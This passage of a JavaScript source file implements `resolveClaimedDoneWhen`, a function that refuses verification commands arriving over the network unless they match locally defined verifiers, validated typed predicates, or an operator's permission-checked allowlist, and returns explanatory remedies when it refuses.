 * @param {{home?: string, repo?: string|null, carriesGuard?: boolean}} [opts]  `repo` lets a typed
 *   done_when be refused when this package's verifier program is inside it,
 *   and is where `repo-tests` reads its declared command and test files;
 *   `carriesGuard` says the caller writes `invariants` into the contract —
 *   without it `repo-tests` is refused (see `resolveRepoTestsBar`)
 * @returns {{ok: true, doneWhen: string|null, provenance: string, source: "absent"|"vocabulary"|"typed"|"allowlist", verifier?: string, typed?: object, invariants?: object[], passLabel?: string, guardedFiles?: number}
 *          |{ok: false, error: string, blocked: {missing: string, why: string, do: string}}}
 */
export function resolveClaimedDoneWhen(raw, { home = homedir(), repo = null, carriesGuard = false } = {}) {
  // A typed done_when — an object, or the JSON text of one — is decided here,
  // before the string vocabulary sees anything. Malformed is refused by name;
  // it never falls through to be read as a command string.
  const typedIn = parseTypedDoneWhen(raw);
  if (typedIn.error) {
    return {
      ok: false,
      error: `typed done_when refused: ${typedIn.error}`,
      blocked: {
        missing: "a well-formed typed done_when",
        why: typedIn.error,
        do: `Re-queue the mission with exactly one of: ${TYPED_SHAPES}`,
      },
    };
  }
  if (typedIn.typed && typedIn.typed.verifier === "repo-tests") {
    // Not this package's program: stwin's verifier runs the repository's own
    // `npm test`, so the self-build question below does not arise. The guard
    // does, and only a caller that writes it may ask.
    return resolveRepoTestsBar(typedIn.typed, { repo, carriesGuard });
  }
  if (typedIn.typed) {
    const inside = typedScriptInsideRepo(repo);
    if (inside) {
      return {
        ok: false,
        error: `typed done_when refused: ${inside}`,
        blocked: {
          missing: "a verifier program the mission cannot edit",
          why: inside,
          do: "Run this mission from a `morning` installed outside the repository it verifies (the release tarball), or name a whole-suite verifier instead.",
        },
      };
    }
    // A department bar carries the commit its mission starts from. With a
    // repository that has none, the bar is refused here, by name, rather than
    // written into a contract its verifier would refuse at grade time.
    let base = null;
    if (typedIn.typed.verifier === "department" && repo) {
      const b = departmentBase(repo);
      if (b.error) {
        return {
          ok: false,
          error: `typed done_when refused: ${b.error}`,
          blocked: {
            missing: "a committed HEAD to grade the department deliverable against",
            why: b.error,
            do: "Commit the repository's current state, then re-queue the mission.",
          },
        };
      }
      base = b.base;
    }
    return {
      ok: true,
      // The program is this machine's; the wire supplied two validated arguments
      // (and, for a department bar, this machine added the base it read).
      doneWhen: typedDoneWhenCommand(typedIn.typed, base ? { base } : {}),
      provenance: "remote",
      source: "typed",
      verifier: typedIn.typed.verifier,
      typed: typedIn.typed,
    };
  }

  const text = typeof raw === "string" ? raw.trim() : "";

  // No done_when at all is not a refusal: the mission simply did not name one,
  // and runMission's own local default applies. Nothing came off the wire, so
  // nothing is marked as having done.
  if (!text) return { ok: true, doneWhen: null, provenance: "local", source: "absent" };

  const verifier = ALIASES.get(normalise(text));
  if (verifier) {
    return {
      ok: true,
      // The command text is THIS machine's, not the wire's. The wire only chose.
      doneWhen: VERIFIERS[verifier],
      provenance: "remote",
      source: "vocabulary",
      verifier,
    };
  }

  const allow = readAllowedCommands(home);
  if (!allow.ok) {
    return {
      ok: false,
      error: `allowlist refused: ${allow.insecure}`,
      blocked: {
        missing: `a trustworthy ${morningPathForDisplay("allowed-commands")}`,
        why: allow.insecure,
        // The remedy tracks the reason. A directory another account may write
        // is not fixed by `chmod 600` on the file inside it, and telling the
        // operator to run that would be a way out that does not lead out.
        do: allow.remedy || `chmod 600 ${allow.path}`,
      },
    };
  }
  if (allow.commands.has(text)) {
    return {
      // The operator wrote this exact string, on this machine, in a file no
      // network request can reach. That IS the authorisation, so the resulting
      // contract may carry an operator provenance and keep its policy rule.
      ok: true,
      doneWhen: text,
      provenance: "operator",
      source: "allowlist",
    };
  }

  const names = Object.keys(VERIFIERS).join(", ");
  return {
    ok: false,
    error: `refusing to run a done_when this machine did not author: ${JSON.stringify(text.slice(0, 200))}`,
    blocked: {
      missing: "an authorised done_when",
      why: "A command that arrived over the network is not executed here. "
        + "It matched no local verifier and is not in the operator's allowlist.",
      do: `Re-queue the mission with one of: ${names}; or a typed predicate about the work itself: ${TYPED_SHAPES}`
        + ` — or, if this exact command is genuinely wanted on this machine, run`
        + ` \`morning allow ${JSON.stringify(text.slice(0, 200))}\` here and re-queue.`
        + ` (That writes ${allowedCommandsPath(home)}, one command per line, 0600.)`,
    },
  };
}
